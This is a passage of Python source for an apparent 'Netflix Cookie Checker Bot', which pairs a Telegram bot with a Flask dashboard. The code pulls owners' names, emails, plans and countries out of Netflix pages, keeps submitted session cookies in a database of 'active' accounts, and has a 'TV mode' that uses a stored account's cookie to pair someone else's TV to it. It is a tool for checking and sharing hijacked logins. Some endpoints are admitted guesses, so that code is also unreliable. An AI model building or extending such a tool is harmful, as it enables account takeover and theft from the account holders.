        return {"ok": False, "reason": "Redirected to login"}

    def find(pattern: str) -> Optional[str]:
        m = re.search(pattern, txt)
        return decode_text(m.group(1)) if m else None

    name = find(r'"accountOwnerName"\s*:\s*"([^"]+)"') or find(r'"firstName"\s*:\s*"([^"]+)"')
    plan_raw = find(r'localizedPlanName.{1,50}?value":"([^"]+)"') or find(r'"planName"\s*:\s*"([^"]+)"')
    plan = plan_raw or None
    country = (
        find(r'"countryOfSignup"\s*:\s*"([^"]+)"')
        or find(r'"countryCode"\s*:\s*"([^"]+)"')
        or find(r'"currentCountry"\s*:\s*"([^"]+)"')
    )
    email = (
        find(r'"emailAddress"\s*:\s*"([^"]+)"')
        or find(r'"email"\s*:\s*"([^"]+)"')
        or find(r'"loginId"\s*:\s*"([^"]+)"')
    )
    
    return {
        "name": name or "Unknown",
        "plan": plan or "Unknown",
        "country": country or "Unknown",
        "email": email or "Unknown"
    }

# --- NUEVAS FUNCIONES PARA EL MODO TV AUTOMÁTICO ---

def _load_internal_cookies():
    """Carga las cookies internas desde un archivo o BD si no hay variables de entorno."""
    # Intenta leer de un archivo local 'internal_cookies.txt' si existe
    try:
        with open('internal_cookies.txt', 'r') as f:
            return f.read().strip()
    except FileNotFoundError:
        # Si no hay archivo, intenta obtener la primera cuenta activa de la BD
        conn = sqlite3.connect(DB_FILE)
        c = conn.cursor()
        c.execute("SELECT cookie_header FROM accounts WHERE status='Active' LIMIT 1")
        row = c.fetchone()
        conn.close()
        if row:
            return row[0]
        return None

def _generate_session_token(cookie_header):
    """Genera un token de sesión específico para dispositivos TV usando la API de Netflix."""
    netflix_id = _extract_netflix_id_from_cookie_header(cookie_header)
    if not netflix_id:
        return False, "No se encontró NetflixId", None

    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 9; KAFJWI Build/PPR1.180610.011) AppleWebKit/537.36 Chrome/76.0.3809.132 Mobile Safari/537.36",
        "Cookie": f"NetflixId={netflix_id}"
    }
    
    # Endpoint simplificado para obtener el token de sesión rápido
    url = "https://www.netflix.com/api/v2/session-tokens"
    params = {"protocol": "HLS", "deviceVersion": "1", "deviceProfileVersion": "1"}
    
    try:
        r = requests.get(url, headers=headers, params=params, timeout=10)
        if r.status_code == 200:
            data = r.json()
            token = data.get("sessionToken")
            if token:
                return True, "Token generado", token
        return False, "Error generando token", None
    except Exception as e:
        return False, str(e), None

def _validate_tv_pairing(cookie_header, code):
    """
    Esta es la función mágica. 
    Simula que el usuario ingresó el código en la TV.
    """
    # Paso 1: Generar token de sesión
    ok, msg, session_token = _generate_session_token(cookie_header)
    if not ok:
        return False, f"❌ Error interno: {msg}"

    netflix_id = _extract_netflix_id_from_cookie_header(cookie_header)
    
    # Paso 2: Llamar a la API de emparejamiento de dispositivos
    pairing_url = f"https://www.netflix.com/api/v2/userdevices/devices/{netflix_id}/pairing"
    
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 9; KAFJWI)",
        "Cookie": f"NetflixId={netflix_id}; SecureNetflixId=...", 
        "Content-Type": "application/json"
    }
    
    payload = {
        "code": code,
        "sessionToken": session_token
    }
    
    try:
        # Nota: La URL exacta puede variar según la versión de la API de Netflix
        # A veces usan POST a /api/v2/userdevices/devices/pairing
        r = requests.post(
            "https://www.netflix.com/api/v2/userdevices/devices/pairing",
            json=payload,
            headers=headers,
            timeout=10
        )
        
        if r.status_code == 200:
            return True, "✅ ¡Conexión exitosa! Tu perfil ya está cargando en la TV."
        else:
            # Si falla, a menudo es porque el código expiró o ya fue usado
            return False, f"❌ Código inválido o expirado. Inténtalo de nuevo. (Error {r.status_code})"
            
    except Exception as e:
        return False, f"❌ Error de conexión: {str(e)}"

def _build_cookie_header_tv(raw_cookies):
    """Asegura que las cookies tengan el formato correcto para TV."""
    # Reutiliza la lógica de parseo que ya tienes
    return _build_cookie_header(raw_cookies)

# --- HANDLERS ---

def run_bot_in_thread():
    """Run bot in a separate thread with signal handling disabled"""
    global application

    logger.info("=" * 60)
    logger.info("🤖 NETFLIX COOKIE CHECKER BOT")
    logger.info("=" * 60)

    if not BOT_TOKEN:
        logger.error("❌ BOT_TOKEN not set!")
        return

    try:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)

        logger.info("✅ Event loop created")
        logger.info("🏗️ Building application...")

        application = ApplicationBuilder().token(BOT_TOKEN).build()

        logger.info("✅ Application built successfully")
        logger.info("📌 Adding handlers...")

        application.add_handler(CommandHandler("start", start))
        application.add_handler(CommandHandler("help", help_command))
        application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_cookie_text))
        application.add_handler(CallbackQueryHandler(button_handler))

        logger.info("✅ Handlers registered")
        logger.info("🚀 Starting polling...\n")

        loop.run_until_complete(
            application.run_polling(
                allowed_updates=Update.ALL_TYPES,
                stop_signals=()
            )
        )

    except Exception as e:
        logger.error(f"❌ Bot error: {e}", exc_info=True)
        application = None
    finally:
        try:
            loop.close()
        except:
            pass
        logger.info("🛑 Bot stopped")


@app_flask.route("/", methods=["GET"])
def index():
    bot_status = "🟢 Running" if application else "🔴 Stopped"
    accounts = get_all_accounts_from_db()

    table_rows = ""
    if accounts:
        for acc in accounts:
            acc_id, acc_id_val, acc_status = acc
            status_color = "#d4edda" if acc_status == 'Active' else "#f8d7da"
            table_rows += f"<tr style='background-color:{status_color};'><td>{acc_id}</td><td>{acc_id_val[:10]}...</td><td>{acc_status}</td></tr>\n"
    else:
        table_rows = "<tr><td colspan='3'>No hay cuentas guardadas aún.</td></tr>"

    return f"""
    <html>
        <head>
            <title>Netflix Cookie Checker Bot</title>
            <style>
                body {{ font-family: Arial; margin: 40px; background-color: #f5f5f5; }}
                .container {{ background: white; padding: 30px; border-radius: 10px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); max-width: 800px; margin: auto; }}
                .status {{ padding: 20px; border-radius: 5px; margin: 20px 0; }}
                .running {{ background-color: #d4edda; color: #155724; }}
                .stopped {{ background-color: #f8d7da; color: #721c24; }}
                h1 {{ color: #333; text-align: center; }}
                a {{ color: #007bff; text-decoration: none; }}
                a:hover {{ text-decoration: underline; }}
                table {{ width: 100%; border-collapse: collapse; margin-top: 20px; }}
                th, td {{ padding: 10px; border: 1px solid #ddd; text-align: left; }}
                th {{ background-color: #f2f2f2; }}
            </style>
        </head>
        <body>
            <div class="container">
                <h1>✅ Netflix Cookie Checker Bot</h1>
                <div class="status {'running' if application else 'stopped'}">
                    <p><b>Bot Status:</b> {bot_status}</p>
                    <p><b>BOT_TOKEN:</b> {'✅ Set' if BOT_TOKEN else '❌ Not Set'}</p>
                    <p><b>BOT_link: <a href="https://t.me/Cook2linkbot">Redirect</a></b></p>
                    <p><b>Port:</b> {PORT}</p>
                </div>

                <h3>📂 Mis Cuentas Guardadas (Base de Datos)</h3>
                <table>
                    <thead>
                        <tr>
                            <th>ID</th>
                            <th>Netflix ID</th>
                            <th>Estado</th>
                        </tr>
                    </thead>
                    <tbody>
                        {table_rows}
                    </tbody>
                </table>

                <hr>
                <p style="text-align:center"><a href="/health">Check Health</a></p>
            </div>
        </body>
    </html>
    """, 200


@app_flask.route("/health", methods=["GET"])
def health():
    status = "healthy" if application else "unhealthy"
    return {
        "status": status,
        "bot_running": application is not None,
        "bot_token_set": bool(BOT_TOKEN),
        "timestamp": time.time()
    }, 200 if application else 503


if __name__ == "__main__":
    logger.info(f"\n📌 PORT: {PORT}")
    logger.info(f"📌 BOT_TOKEN: {'✅ SET' if BOT_TOKEN else '❌ NOT SET'}\n")

    if not BOT_TOKEN:
        logger.error("❌ BOT_TOKEN environment variable is not set!")
        sys.exit(1)

    bot_thread = Thread(target=run_bot_in_thread, daemon=False)
    bot_thread.start()

    time.sleep(5)

    logger.info(f"🚀 Starting Flask server on port {PORT}\n")

    try:
        app_flask.run(host="0.0.0.0", port=PORT, debug=False, use_reloader=False, threaded=True)
    except KeyboardInterrupt:
        logger.info("🛑 Keyboard interrupt")
        sys.exit(0)
